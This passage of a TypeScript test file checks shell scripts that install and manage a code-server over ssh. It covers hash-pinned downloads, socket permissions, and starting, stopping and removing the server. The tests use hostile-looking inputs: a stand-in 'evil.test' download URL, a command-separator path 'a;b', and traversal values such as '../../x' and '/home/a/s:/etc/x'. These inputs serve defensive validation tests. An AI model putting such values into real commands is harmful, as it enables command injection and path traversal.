import { execFileSync, spawn } from "node:child_process";
import { createHash } from "node:crypto";
import {
	chmodSync,
	existsSync,
	mkdirSync,
	mkdtempSync,
	readdirSync,
	readFileSync,
	rmSync,
	statSync,
	symlinkSync,
	utimesSync,
	writeFileSync,
} from "node:fs";
import { createServer, type Server } from "node:http";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, test } from "vitest";
import {
	CHECK_SERVER_SCRIPT,
	DETECT_SCRIPT,
	INSTALL_SCRIPT,
	installArgs,
	missingToolMessage,
	PROBE_SCRIPT,
	parseAnswer,
	parseDetected,
	REMOVE_SCRIPT,
	ScriptRefusal,
	START_SCRIPT,
	STOP_SCRIPT,
	serverRefusal,
	startArgs,
} from "./scripts.js";

// The scripts run for real here, with the local sh and curl, against a fake release tarball behind a file:// URL (the
// test seam of the install script) and a fake healthz server. Nothing touches the network or the real home directory.

let root: string;
let home: string;
beforeEach(() => {
	root = mkdtempSync(join("/tmp", "nvs-"));
	home = join(root, "home");
	mkdirSync(home);
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

function run(
	script: string,
	args: string[] = [],
	env: Record<string, string | undefined> = {},
): Promise<{ code: number; stdout: string; stderr: string }> {
	return new Promise((resolve, reject) => {
		const child = spawn("/bin/sh", ["-c", script, "neo-script", ...args], {
			env: {
				PATH: "/usr/bin:/bin:/usr/sbin:/sbin",
				HOME: home,
				...env,
			},
		});
		let stdout = "";
		let stderr = "";
		child.stdout.on("data", (c) => {
			stdout += c;
		});
		child.stderr.on("data", (c) => {
			stderr += c;
		});
		child.once("error", reject);
		child.once("close", (code) => resolve({ code: code ?? 1, stdout, stderr }));
	});
}

/** A release tarball like code-server's: one top folder holding bin/code-server. */
function makeTarball(name = "release"): {
	url: string;
	sha256: string;
	size: number;
	file: string;
} {
	const src = join(root, `${name}-src`);
	const top = join(src, "code-server-9.9.9-linux-amd64");
	mkdirSync(join(top, "bin"), { recursive: true });
	writeFileSync(join(top, "bin", "code-server"), "#!/bin/sh\nexit 0\n", {
		mode: 0o755,
	});
	const file = join(root, `${name}.tar.gz`);
	execFileSync("tar", [
		"-czf",
		file,
		"-C",
		src,
		"code-server-9.9.9-linux-amd64",
	]);
	const bytes = readFileSync(file);
	return {
		url: `file://${file}`,
		sha256: createHash("sha256").update(bytes).digest("hex"),
		size: bytes.length,
		file,
	};
}

const installedDir = () => join(home, ".local/share/neo/code-server", "9.9.9");

describe("the install script", () => {
	test("downloads, checks size and hash, unpacks and moves the folder into place; the proof of the hash is kept", async () => {
		const pkg = makeTarball();
		const result = await run(INSTALL_SCRIPT, [
			"9.9.9",
			pkg.url,
			pkg.sha256,
			String(pkg.size),
			"any",
		]);
		expect(result.stdout).toContain("STEP download");
		expect(result.stdout).toContain("STEP verify");
		expect(result.stdout).toContain("STEP unpack");
		expect(parseAnswer(result.stdout)).toEqual({
			kind: "ok",
			detail: installedDir(),
		});
		expect(
			statSync(join(installedDir(), "bin", "code-server")).mode & 0o111,
		).not.toBe(0);
		expect(
			readFileSync(join(installedDir(), ".neo-sha256"), "utf8").trim(),
		).toBe(pkg.sha256);
		// nothing of the work area is left
		expect(readdirSync(join(home, ".local/share/neo/code-server"))).toEqual([
			"9.9.9",
		]);
	});

	test("a folder that is already there with the same proof is not downloaded again", async () => {
		const pkg = makeTarball();
		await run(INSTALL_SCRIPT, [
			"9.9.9",
			pkg.url,
			pkg.sha256,
			String(pkg.size),
			"any",
		]);
		// the file is gone: a second run must not need it
		rmSync(pkg.file);
		const again = await run(INSTALL_SCRIPT, [
			"9.9.9",
			pkg.url,
			pkg.sha256,
			String(pkg.size),
			"any",
		]);
		expect(again.stdout).not.toContain("STEP");
		expect(parseAnswer(again.stdout).kind).toBe("ok");
	});

	test("a download whose SHA-256 differs from the pin is refused and nothing is kept", async () => {
		const pkg = makeTarball();
		const wrong = "0".repeat(64);
		const result = await run(INSTALL_SCRIPT, [
			"9.9.9",
			pkg.url,
			wrong,
			String(pkg.size),
			"any",
		]);
		expect(result.code).toBe(1);
		expect(() => parseAnswer(result.stdout)).toThrow(ScriptRefusal);
		try {
			parseAnswer(result.stdout);
		} catch (error) {
			expect((error as ScriptRefusal).scriptCode).toBe("HASH");
			expect((error as ScriptRefusal).message).toMatch(
				/does not match the pinned SHA-256: refused/,
			);
		}
		expect(result.stdout).not.toContain("STEP unpack");
		expect(existsSync(installedDir())).toBe(false);
		expect(readdirSync(join(home, ".local/share/neo/code-server"))).toEqual([]);
	});

	test("a different size is refused before it is hashed", async () => {
		const pkg = makeTarball();
		const result = await run(INSTALL_SCRIPT, [
			"9.9.9",
			pkg.url,
			pkg.sha256,
			String(pkg.size + 1),
			"any",
		]);
		expect(result.stdout).toMatch(/^ERR SIZE /m);
		expect(result.stdout).not.toContain("STEP unpack");
		expect(existsSync(installedDir())).toBe(false);
	});

	test("a tampered file with the right size is caught by the hash", async () => {
		const pkg = makeTarball();
		const bytes = readFileSync(pkg.file);
		bytes[bytes.length - 1] = (bytes[bytes.length - 1] ?? 0) ^ 0xff;
		writeFileSync(pkg.file, bytes);
		const result = await run(INSTALL_SCRIPT, [
			"9.9.9",
			pkg.url,
			pkg.sha256,
			String(pkg.size),
			"any",
		]);
		expect(result.stdout).toMatch(/^ERR HASH /m);
		expect(existsSync(installedDir())).toBe(false);
	});

	test("a machine that cannot reach the download says so (offline), and keeps nothing", async () => {
		const result = await run(INSTALL_SCRIPT, [
			"9.9.9",
			"http://127.0.0.1:9/code-server.tar.gz",
			"a".repeat(64),
			"10",
			"any",
		]);
		expect(result.stdout).toMatch(
			/^ERR DOWNLOAD could not download it \(does the machine have internet access\?\)/m,
		);
		expect(() => parseAnswer(result.stdout)).toThrow(/internet access/);
		expect(existsSync(installedDir())).toBe(false);
		expect(readdirSync(join(home, ".local/share/neo/code-server"))).toEqual([]);
	});

	test("without the test seam only https is downloaded", async () => {
		const pkg = makeTarball();
		const result = await run(INSTALL_SCRIPT, [
			"9.9.9",
			pkg.url,
			pkg.sha256,
			String(pkg.size),
		]);
		expect(result.stdout).toMatch(/^ERR ARGS only https downloads/m);
		const http = await run(INSTALL_SCRIPT, [
			"9.9.9",
			"http://example.test/x",
			pkg.sha256,
			String(pkg.size),
		]);
		expect(http.stdout).toMatch(/^ERR ARGS only https downloads/m);
	});

	test("bad arguments, a missing home and a home with odd characters are refused", async () => {
		const pkg = makeTarball();
		expect(
			(await run(INSTALL_SCRIPT, ["9.9.9 x", pkg.url, pkg.sha256, "1", "any"]))
				.stdout,
		).toMatch(/^ERR ARGS bad version/m);
		expect(
			(await run(INSTALL_SCRIPT, ["9.9.9", pkg.url, "ABC", "1", "any"])).stdout,
		).toMatch(/^ERR ARGS bad hash/m);
		expect(
			(await run(INSTALL_SCRIPT, ["9.9.9", pkg.url, pkg.sha256, "x", "any"]))
				.stdout,
		).toMatch(/^ERR ARGS bad size/m);
		expect(
			(
				await run(INSTALL_SCRIPT, ["9.9.9", pkg.url, pkg.sha256, "1", "any"], {
					HOME: "",
				})
			).stdout,
		).toMatch(/^ERR NOHOME/m);
		expect(
			(
				await run(INSTALL_SCRIPT, ["9.9.9", pkg.url, pkg.sha256, "1", "any"], {
					HOME: "/tmp/a b",
				})
			).stdout,
		).toMatch(/^ERR NOHOME/m);
	});

	test("installArgs only passes a pinned release URL", () => {
		const pin = {
			url: "https://github.com/coder/code-server/releases/download/v1/x.tar.gz",
			sha256: "a".repeat(64),
			size: 5,
		};
		expect(installArgs("1.0.0", pin)).toEqual([
			"1.0.0",
			pin.url,
			pin.sha256,
			"5",
		]);
		expect(() =>
			installArgs("1.0.0", { ...pin, url: "https://evil.test/x.tar.gz" }),
		).toThrow(/pinned/);
	});
});

describe("the install script: limits and leftovers", () => {
	test("a download longer than the pin plus a little is cut at that length and refused", async () => {
		const big = join(root, "big.bin");
		writeFileSync(big, Buffer.alloc(3 * 1024 * 1024, 1));
		const result = await run(INSTALL_SCRIPT, [
			"9.9.9",
			`file://${big}`,
			"a".repeat(64),
			"10",
			"any",
		]);
		// 10 bytes pinned + 1 MiB of slack: curl refuses a file that announces more
		expect(result.stdout).toMatch(
			/^ERR SIZE the download is larger than the pinned 10 bytes/m,
		);
		expect(existsSync(installedDir())).toBe(false);
		expect(readdirSync(join(home, ".local/share/neo/code-server"))).toEqual([]);
	});

	test("a server that streams without a length is cut as well, and the file never holds more than the pin plus the slack", async () => {
		let sent = 0;
		const server = createServer((_req, res) => {
			const chunk = Buffer.alloc(256 * 1024, 2);
			const timer = setInterval(() => {
				if (res.destroyed || sent > 64 * 1024 * 1024) {
					clearInterval(timer);
					return;
				}
				sent += chunk.length;
				res.write(chunk);
			}, 1);
			res.on("close", () => clearInterval(timer));
		});
		await new Promise<void>((resolve) =>
			server.listen(0, "127.0.0.1", resolve),
		);
		const address = server.address();
		const port = typeof address === "object" && address ? address.port : 0;
		try {
			const result = await run(INSTALL_SCRIPT, [
				"9.9.9",
				`http://127.0.0.1:${port}/x.tar.gz`,
				"a".repeat(64),
				"10",
				"any",
			]);
			expect(result.stdout).toMatch(/^ERR SIZE /m);
			// the sender was stopped long before the 64 MiB it would have sent
			expect(sent).toBeLessThan(16 * 1024 * 1024);
			expect(readdirSync(join(home, ".local/share/neo/code-server"))).toEqual(
				[],
			);
		} finally {
			server.closeAllConnections();
			server.close();
		}
	});

	test("the temp folders of runs that were killed are swept; one of a live process is left", async () => {
		const area = join(home, ".local/share/neo/code-server");
		mkdirSync(join(area, ".tmp.99999999"), { recursive: true });
		writeFileSync(join(area, ".tmp.99999999", "pkg.tar.gz"), "x".repeat(1000));
		mkdirSync(join(area, ".tmp.junk"), { recursive: true });
		mkdirSync(join(area, `.tmp.${process.pid}`), { recursive: true });
		const pkg = makeTarball();
		const result = await run(INSTALL_SCRIPT, [
			"9.9.9",
			pkg.url,
			pkg.sha256,
			String(pkg.size),
			"any",
		]);
		expect(parseAnswer(result.stdout).kind).toBe("ok");
		expect(readdirSync(area).sort()).toEqual(
			["9.9.9", `.tmp.${process.pid}`].sort(),
		);
	});
});

// ---- the server's scripts, with a fake code-server and fake tmux / systemd -----------------------------------------------
//
// The fake code-server is a node script that listens on the --socket it is given and logs the line the real one logs. The fake
// tmux and systemctl keep their state in files and start the command they are given in the background, as the real ones do, so
// the process the scripts look at is a real process with the real command line.

const NODE = process.execPath;

function installFakeServer(body = "listen"): string {
	const bin = join(home, ".local/share/neo/code-server/9.9.9/bin");
	mkdirSync(bin, { recursive: true });
	const script =
		body === "listen"
			? `#!${NODE}
const net = require("node:net");
const i = process.argv.indexOf("--socket");
const server = net.createServer((c) => c.end());
server.listen(process.argv[i + 1], () => console.log("HTTP server listening on http+unix://" + process.argv[i + 1]));
setTimeout(() => {}, 600000);
`
			: `#!/bin/sh\necho "Error: listen EADDRINUSE: address already in use"\nexit 1\n`;
	writeFileSync(join(bin, "code-server"), script, { mode: 0o755 });
	return join(bin, "code-server");
}

/** A directory of fake tmux, systemctl and systemd-run whose state lives in `dir`; put first on PATH. */
function installFakeBins(): { dir: string; state: string; path: string } {
	const dir = join(root, "bin");
	const state = join(root, "fake-state");
	mkdirSync(dir, { recursive: true });
	mkdirSync(state, { recursive: true });
	const last = 'for last in "$@"; do :; done';
	const start = `sh -c "$last" </dev/null >/dev/null 2>&1 &\necho $! > ${state}/pid\n: > ${state}/alive`;
	writeFileSync(
		join(dir, "tmux"),
		`#!/bin/sh
case "$*" in
*has-session*) [ -f ${state}/alive ] ;;
*list-panes*) cat ${state}/pid ;;
*kill-session*) [ -f ${state}/pid ] && kill "$(cat ${state}/pid)" 2>/dev/null; rm -f ${state}/alive ${state}/pid; exit 0 ;;
*new-session*) ${last}
${start}
;;
esac
`,
		{ mode: 0o755 },
	);
	writeFileSync(
		join(dir, "systemctl"),
		`#!/bin/sh
case "$*" in
*is-active*) [ -f ${state}/alive ] ;;
*MainPID*) cat ${state}/pid ;;
*"stop neo-code-server"*) [ -f ${state}/pid ] && kill "$(cat ${state}/pid)" 2>/dev/null; rm -f ${state}/alive ${state}/pid; exit 0 ;;
esac
`,
		{ mode: 0o755 },
	);
	writeFileSync(
		join(dir, "systemd-run"),
		`#!/bin/sh
${last}
${start}
`,
		{ mode: 0o755 },
	);
	return { dir, state, path: `${dir}:/usr/bin:/bin:/usr/sbin:/sbin` };
}

const stateFile = () => join(home, ".local/share/neo/code-server-data/state");
const sockPath = () => join(home, ".local/share/neo/code-server-run/s");
const startWith = (mode: "tmux" | "systemd") =>
	startArgs({
		version: "9.9.9",
		idleSeconds: 1920,
		mode,
		tmuxConf: "/nonexistent/tmux.conf",
	});

describe("the probe, start and stop scripts", () => {
	let fake: ReturnType<typeof installFakeBins>;
	const foreign: Server[] = [];
	beforeEach(() => {
		fake = installFakeBins();
	});
	afterEach(async () => {
		// whatever the fake tmux started
		try {
			process.kill(Number(readFileSync(join(fake.state, "pid"), "utf8")));
		} catch {
			// nothing was started, or it ended
		}
		for (const server of foreign.splice(0)) server.close();
	});

	const env = (extra: Record<string, string> = {}) => ({
		PATH: fake.path,
		...extra,
	});

	/** A program of someone else that listens on `path` (a unix socket). */
	async function foreignListener(path: string): Promise<void> {
		mkdirSync(join(path, ".."), { recursive: true });
		const server = createServer((_req, res) => res.end('{"status":"alive"}'));
		foreign.push(server);
		await new Promise<void>((resolve) => server.listen(path, resolve));
	}

	function writeState(fields: Record<string, string | number>) {
		mkdirSync(join(home, ".local/share/neo/code-server-data"), {
			recursive: true,
		});
		writeFileSync(
			stateFile(),
			`${Object.entries(fields)
				.map(([k, v]) => `${k}=${v}`)
				.join("\n")}\n`,
		);
	}

	// running from before there were marks: who else it belongs to is not known, and that is written down too
	test("a server found running marks who attaches to it, a look without a name does not", async () => {
		installFakeServer();
		expect(
			parseAnswer((await run(START_SCRIPT, startWith("tmux"), env())).stdout)
				.kind,
		).toBe("ok");
		const users = join(home, ".local/share/neo/code-server-data/used-by");
		await run(PROBE_SCRIPT, [], env());
		expect(existsSync(users)).toBe(false);
		expect(
			parseAnswer((await run(PROBE_SCRIPT, ["host"], env())).stdout).kind,
		).toBe("running");
		expect(readdirSync(users).sort()).toEqual(["before", "host"]);
	});

	test("probe says STOPPED with no state file", async () => {
		expect(parseAnswer((await run(PROBE_SCRIPT, [], env())).stdout)).toEqual({
			kind: "stopped",
		});
	});

	test("a fresh start listens on the socket only, records what a later look needs, and the probe finds it again with the heartbeat and the time since the start", async () => {
		installFakeServer();
		const started = await run(START_SCRIPT, startWith("tmux"), env());
		expect(started.stdout.trim().split("\n").at(-1)).toBe(`OK ${sockPath()}`);
		expect(statSync(sockPath()).isSocket()).toBe(true);
		// the directory of the socket is the protection: the user's only
		expect(statSync(join(sockPath(), "..")).mode & 0o777).toBe(0o700);
		const recorded = readFileSync(stateFile(), "utf8");
		expect(recorded).toContain(`sock=${sockPath()}`);
		expect(recorded).toContain("mode=tmux");
		expect(recorded).toMatch(/^pid=\d+$/m);

		const now = Math.floor(Date.now() / 1000);
		const xdg = join(root, "xdg");
		mkdirSync(join(xdg, "code-server"), { recursive: true });
		const heartbeat = join(xdg, "code-server", "heartbeat");
		writeFileSync(heartbeat, "");
		utimesSync(heartbeat, now - 120, now - 120);
		const answer = parseAnswer(
			(await run(PROBE_SCRIPT, [], env({ XDG_DATA_HOME: xdg }))).stdout,
		);
		expect(answer).toMatchObject({
			kind: "running",
			socket: sockPath(),
			version: "9.9.9",
		});
		if (answer.kind !== "running") return;
		expect(answer.heartbeatAgeSec).toBeGreaterThanOrEqual(119);
		expect(answer.heartbeatAgeSec).toBeLessThanOrEqual(130);
		expect(answer.sinceStartSec).toBeGreaterThanOrEqual(0);
		expect(answer.sinceStartSec).toBeLessThanOrEqual(30);
	}, 30_000);

	test("the server's command line is exact: a socket of mode 600, no TCP bind, no auth, no telemetry, own directories", () => {
		expect(START_SCRIPT).toContain(
			"--socket $sock --socket-mode 600 --auth none",
		);
		expect(START_SCRIPT).toContain(
			"--disable-telemetry --disable-update-check",
		);
		expect(START_SCRIPT).toContain(
			"--user-data-dir $data/user --extensions-dir $data/extensions",
		);
		expect(START_SCRIPT).toContain("--idle-timeout-seconds $idle");
		expect(START_SCRIPT).not.toContain("--bind-addr");
		expect(START_SCRIPT).not.toContain("127.0.0.1");
		expect(START_SCRIPT).not.toContain("0.0.0.0");
	});

	test("a start with the server already running (ours) reuses it and starts nothing", async () => {
		installFakeServer();
		await run(START_SCRIPT, startWith("tmux"), env());
		const pid = readFileSync(join(fake.state, "pid"), "utf8");
		const again = await run(START_SCRIPT, startWith("tmux"), env());
		expect(again.stdout.trim().split("\n").at(-1)).toBe(
			`OK ${sockPath()} reused`,
		);
		expect(again.stdout).not.toContain("STEP start");
		expect(readFileSync(join(fake.state, "pid"), "utf8")).toBe(pid);
	}, 30_000);

	test("the systemd mode starts and is found through the user unit", async () => {
		installFakeServer();
		const started = await run(START_SCRIPT, startWith("systemd"), env());
		expect(started.stdout.trim().split("\n").at(-1)).toBe(`OK ${sockPath()}`);
		expect(readFileSync(stateFile(), "utf8")).toContain("mode=systemd");
		expect(parseAnswer((await run(PROBE_SCRIPT, [], env())).stdout).kind).toBe(
			"running",
		);
	}, 30_000);

	test("a state left behind (the server idled out or crashed, the session is gone) is STOPPED, and the state is deleted", async () => {
		installFakeServer();
		await run(START_SCRIPT, startWith("tmux"), env());
		// the unit/session ends but the state file stays, as after an idle stop or a reboot
		await run(STOP_SCRIPT, [], env());
		writeState({
			sock: sockPath(),
			version: "9.9.9",
			mode: "tmux",
			started: 1,
			pid: 12345,
		});
		expect(parseAnswer((await run(PROBE_SCRIPT, [], env())).stdout)).toEqual({
			kind: "stopped",
		});
		expect(existsSync(stateFile())).toBe(false);
	}, 30_000);

	test("a FOREIGN listener on the socket path is not adopted: probe says STOPPED, and a start replaces it with its own server", async () => {
		await foreignListener(sockPath());
		// a stale state of an earlier server of ours, and a session that is gone
		writeState({
			sock: sockPath(),
			version: "9.9.9",
			mode: "tmux",
			started: 1,
			pid: 12345,
		});
		expect(parseAnswer((await run(PROBE_SCRIPT, [], env())).stdout)).toEqual({
			kind: "stopped",
		});
		expect(existsSync(stateFile())).toBe(false);

		writeState({
			sock: sockPath(),
			version: "9.9.9",
			mode: "tmux",
			started: 1,
			pid: 12345,
		});
		installFakeServer();
		const started = await run(START_SCRIPT, startWith("tmux"), env());
		expect(started.stdout).toContain("STEP start");
		expect(started.stdout).not.toContain("reused");
		expect(started.stdout.trim().split("\n").at(-1)).toBe(`OK ${sockPath()}`);
	}, 30_000);

	test("a session of ours that is alive but whose process is another one (another pid, or another command line) is not ours", async () => {
		installFakeServer();
		await run(START_SCRIPT, startWith("tmux"), env());
		const real = readFileSync(stateFile(), "utf8");
		// the recorded pid differs from the session's process
		writeFileSync(stateFile(), real.replace(/^pid=\d+$/m, "pid=1"));
		expect(parseAnswer((await run(PROBE_SCRIPT, [], env())).stdout).kind).toBe(
			"stopped",
		);
		expect(existsSync(stateFile())).toBe(false);
		// the session's process is alive and recorded, but was not started with our socket
		const other = spawn(NODE, ["-e", "setTimeout(()=>{},60000)"]);
		try {
			writeFileSync(join(fake.state, "pid"), `${other.pid}\n`);
			writeFileSync(
				stateFile(),
				real.replace(/^pid=\d+$/m, `pid=${other.pid}`),
			);
			expect(
				parseAnswer((await run(PROBE_SCRIPT, [], env())).stdout).kind,
			).toBe("stopped");
		} finally {
			other.kill();
		}
	}, 30_000);

	test("a state that names another socket is not ours", async () => {
		installFakeServer();
		await run(START_SCRIPT, startWith("tmux"), env());
		const real = readFileSync(stateFile(), "utf8");
		writeFileSync(
			stateFile(),
			real.replace(/^sock=.*$/m, "sock=/tmp/other.sock"),
		);
		expect(parseAnswer((await run(PROBE_SCRIPT, [], env())).stdout).kind).toBe(
			"stopped",
		);
	}, 30_000);

	test("a server that cannot listen (the socket is taken) is an error that stops what was started", async () => {
		installFakeServer("busy");
		const result = await run(START_SCRIPT, startWith("tmux"), env());
		expect(result.stdout).toMatch(/^ERR BUSY /m);
		expect(existsSync(stateFile())).toBe(false);
		expect(existsSync(join(fake.state, "alive"))).toBe(false);
	}, 30_000);

	test("start refuses what is not installed, bad arguments, a tmux conf path with odd characters, a path too long for a socket and a socket directory that is a link", async () => {
		expect((await run(START_SCRIPT, startWith("tmux"), env())).stdout).toMatch(
			/^ERR NOTINSTALLED VS Code server 9.9.9 is not installed/m,
		);
		installFakeServer();
		expect(
			(
				await run(
					START_SCRIPT,
					[...startWith("tmux").slice(0, 2), "launch", "x"],
					env(),
				)
			).stdout,
		).toMatch(/^ERR ARGS bad mode/m);
		expect(
			(
				await run(
					START_SCRIPT,
					startArgs({
						version: "9.9.9",
						idleSeconds: 1,
						mode: "tmux",
						tmuxConf: "a;b",
					}),
					env(),
				)
			).stdout,
		).toMatch(/^ERR ARGS bad tmux settings path/m);
		expect(
			(await run(START_SCRIPT, ["9.9.9", "x", "tmux", "x"], env())).stdout,
		).toMatch(/^ERR ARGS bad idle time/m);

		const longHome = join(root, "h".repeat(70), "n".repeat(30));
		mkdirSync(join(longHome, ".local/share/neo/code-server/9.9.9/bin"), {
			recursive: true,
		});
		writeFileSync(
			join(longHome, ".local/share/neo/code-server/9.9.9/bin/code-server"),
			"#!/bin/sh\nexit 1\n",
			{ mode: 0o755 },
		);
		expect(
			(await run(START_SCRIPT, startWith("tmux"), env({ HOME: longHome })))
				.stdout,
		).toMatch(/^ERR PATH /m);

		// the directory of the socket is open to its group or to others (a chmod that did not take): refused
		const runDir = join(home, ".local/share/neo/code-server-run");
		for (const mode of [0o750, 0o755, 0o770, 0o705]) {
			mkdirSync(runDir, { recursive: true });
			chmodSync(runDir, mode);
			writeFileSync(join(fake.dir, "chmod"), "#!/bin/sh\nexit 0\n", {
				mode: 0o755,
			});
			expect(
				(await run(START_SCRIPT, startWith("tmux"), env())).stdout,
				mode.toString(8),
			).toMatch(/^ERR DATA .* is open to other users/m);
			rmSync(join(fake.dir, "chmod"));
		}
		chmodSync(runDir, 0o700);
		rmSync(runDir, { recursive: true, force: true });

		// the directory of the socket is a link to somewhere else: refused, not followed
		symlinkSync(root, join(home, ".local/share/neo/code-server-run"));
		expect((await run(START_SCRIPT, startWith("tmux"), env())).stdout).toMatch(
			/^ERR DATA .* is not a directory of this user/m,
		);
	});

	test("stop ends the session or unit, forgets the state and removes the socket, and answers OK even when nothing runs", async () => {
		installFakeServer();
		await run(START_SCRIPT, startWith("tmux"), env());
		expect(existsSync(sockPath())).toBe(true);
		const result = await run(STOP_SCRIPT, [], env());
		expect(parseAnswer(result.stdout)).toMatchObject({ kind: "ok" });
		expect(existsSync(stateFile())).toBe(false);
		expect(existsSync(sockPath())).toBe(false);
		expect(parseAnswer((await run(STOP_SCRIPT, [], env())).stdout).kind).toBe(
			"ok",
		);
		expect(parseAnswer((await run(PROBE_SCRIPT, [], env())).stdout).kind).toBe(
			"stopped",
		);
	}, 30_000);
});

describe("the detect script", () => {
	test("tells the system, the CPU and the tools; the answer parses", async () => {
		const result = await run(DETECT_SCRIPT);
		const found = parseDetected(result.stdout);
		expect(found.os).toBe(execFileSync("uname", ["-s"]).toString().trim());
		expect(found.arch).toBe(execFileSync("uname", ["-m"]).toString().trim());
		expect(found.fetch).toBe("curl");
		expect(found.hash).toBe(true);
		expect(found.tar).toBe(true);
		expect(found.freeKb).toBeGreaterThan(0);
		expect(parseAnswer(result.stdout)).toEqual({
			kind: "ok",
			detail: "detected",
		});
	});

	test("reports a missing tool: with a PATH that has none of them", async () => {
		const result = await run(DETECT_SCRIPT, [], { PATH: "/nonexistent" });
		// uname, df and tail are missing too: what matters is the tool flags and that it still answers
		const found = parseDetected(result.stdout);
		expect(found.fetch).toBe("none");
		expect(found.hash).toBe(false);
		expect(found.tar).toBe(false);
		expect(found.tmux).toBe(false);
		expect(found.systemd).toBe(false);
		expect(missingToolMessage(found)).toMatch(/needs curl or wget/);
	});
});

describe("reading what a script said", () => {
	test("the last answer line wins; ERR becomes a refusal with the machine's own sentence and a code", () => {
		expect(parseAnswer("STEP download\nOK /home/a/x\n")).toEqual({
			kind: "ok",
			detail: "/home/a/x",
		});
		expect(() =>
			parseAnswer("STEP a\nERR NOSPACE less than 1.5 GB is free\n"),
		).toThrow(/less than 1.5 GB/);
		try {
			parseAnswer("ERR BUSY the socket is in use on the machine\n");
			expect.unreachable();
		} catch (error) {
			expect(error).toBeInstanceOf(ScriptRefusal);
			expect((error as ScriptRefusal).code).toBe("CONFLICT");
			expect((error as ScriptRefusal).scriptCode).toBe("BUSY");
		}
		expect(
			parseAnswer(
				"RUNNING /home/a/.local/share/neo/code-server-run/s 4.144.0 -1 30",
			),
		).toEqual({
			kind: "running",
			socket: "/home/a/.local/share/neo/code-server-run/s",
			version: "4.144.0",
			heartbeatAgeSec: null,
			sinceStartSec: 30,
		});
		expect(parseAnswer("STOPPED")).toEqual({ kind: "stopped" });
	});

	test("no answer at all is an error that carries the first line of stderr; a socket path that could not go into an ssh option is no answer", () => {
		expect(() =>
			parseAnswer(
				"",
				"ssh: connect to host x port 22: Connection refused\nmore",
			),
		).toThrow(/gave no answer: ssh: connect to host x/);
		expect(() => parseAnswer("random\nnoise")).toThrow(/gave no answer/);
		for (const bad of [
			"relative/s",
			"/home/a/../s",
			"/home/a/s:/etc/x",
			`/${"a".repeat(110)}`,
		])
			expect(() => parseAnswer(`RUNNING ${bad} v 1 1`), bad).toThrow(
				/gave no answer/,
			);
	});
});

describe("on a saved server", () => {
	// no tmux server of the computer that runs the test is touched
	const own = () => ({ TMUX_TMPDIR: root });
	const neo = () => join(home, ".local/share/neo");

	test("the check says whether something of what neod installs is there already", async () => {
		const clean = await run(CHECK_SERVER_SCRIPT, [], own());
		expect(parseAnswer(clean.stdout)).toEqual({
			kind: "ok",
			detail: "detected",
		});
		expect(clean.stdout).not.toContain("PRESENT");
		mkdirSync(join(neo(), "code-server-data"), { recursive: true });
		const found = await run(CHECK_SERVER_SCRIPT, [], own());
		expect(found.stdout).toContain("PRESENT yes\n");
		expect(parseDetected(found.stdout).os).not.toBe("");
	});

	const users = () => join(neo(), "code-server-data", "used-by");
	const ME = "srv-0a1b2c3d";
	/** What a start of VS Code by `who` leaves: the mark of who uses the folders. */
	const startedBy = async (who: string) => {
		const probe = await run(PROBE_SCRIPT, [who, "start"], own());
		expect(parseAnswer(probe.stdout)).toEqual({ kind: "stopped" });
		mkdirSync(join(neo(), "code-server/9.9.9"), { recursive: true });
		mkdirSync(join(neo(), "code-server-run"), { recursive: true });
	};

	test("the check says whether neod's own key line allows the forward already", async () => {
		const check = async () =>
			(await run(CHECK_SERVER_SCRIPT, [`neod-${ME}`], own())).stdout;
		expect(await check()).not.toContain("FORWARDS");
		mkdirSync(join(home, ".ssh"));
		const write = (line: string) =>
			writeFileSync(join(home, ".ssh/authorized_keys"), `${line}\n`);
		write(`restrict,pty ssh-ed25519 AAAA neod-${ME}`);
		expect(await check()).not.toContain("FORWARDS");
		write("restrict,pty,port-forwarding ssh-ed25519 AAAA neod-srv-99999999");
		expect(await check()).not.toContain("FORWARDS");
		write(`restrict,pty,port-forwarding ssh-ed25519 AAAA neod-${ME}`);
		const found = await run(CHECK_SERVER_SCRIPT, [`neod-${ME}`], own());
		expect(found.stdout).toContain("FORWARDS yes\n");
		expect(found.code).toBe(0);
		expect(parseAnswer(found.stdout)).toMatchObject({ kind: "ok" });
	});

	test("a look marks nothing, and a user that is no id is not written down", async () => {
		await run(PROBE_SCRIPT, [], own());
		await run(PROBE_SCRIPT, [ME], own());
		await run(PROBE_SCRIPT, ["../../x", "start"], own());
		expect(existsSync(neo())).toBe(false);
	});

	test.each([
		["another saved server of the same account", ["srv-99999999"]],
		["this computer's own VS Code, started later", ["host"]],
		["a machine's", ["7d4a1c52-0b7e-4c3f-9a55-3c1f0e2b8a10"]],
	])(
		"removal keeps what %s uses, and takes only its own mark",
		async (_, more) => {
			for (const who of [ME, ...more]) await startedBy(who);
			writeFileSync(join(neo(), "code-server-data", "settings"), "theirs");
			const result = await run(REMOVE_SCRIPT, [ME], own());
			expect(parseAnswer(result.stdout)).toEqual({
				kind: "ok",
				detail: "kept",
			});
			expect(readdirSync(users())).toEqual(more);
			expect(readdirSync(neo()).sort()).toEqual([
				"code-server",
				"code-server-data",
				"code-server-run",
			]);
		},
	);

	test("removal keeps folders that nothing shows to be this entry's own", async () => {
		mkdirSync(join(neo(), "code-server-data"), { recursive: true });
		const result = await run(REMOVE_SCRIPT, [ME], own());
		expect(parseAnswer(result.stdout)).toMatchObject({ detail: "kept" });
		expect(existsSync(join(neo(), "code-server-data"))).toBe(true);
	});

	// this computer's or a machine's from before there were marks, or an older neod's: an entry that was pointed at this
	// account after its switch-on may start VS Code here, and must not take them when it goes
	test.each([
		["the editor's data", "code-server-data/extensions"],
		["only the program", "code-server/9.9.9"],
	])(
		"folders that were there without any mark stay, whoever starts and removes (%s)",
		async (_, folder) => {
			mkdirSync(join(neo(), folder), { recursive: true });
			writeFileSync(join(neo(), folder, "theirs"), "x");
			// twice: the second start finds the marks of the first
			await run(PROBE_SCRIPT, [ME, "start"], own());
			await run(PROBE_SCRIPT, [ME, "start"], own());
			expect(readdirSync(users()).sort()).toEqual(["before", ME]);
			const result = await run(REMOVE_SCRIPT, [ME], own());
			expect(parseAnswer(result.stdout)).toMatchObject({ detail: "kept" });
			expect(existsSync(join(neo(), folder, "theirs"))).toBe(true);
			// its own mark is gone, the one for what was there stays for the next
			expect(readdirSync(users())).toEqual(["before"]);
		},
	);

	test("a first install that broke off is still this entry's own, and goes with it", async () => {
		await run(PROBE_SCRIPT, [ME, "start"], own());
		mkdirSync(join(neo(), "code-server/.tmp.4242"), { recursive: true });
		// the next try: what lies there now is what this entry's first one left
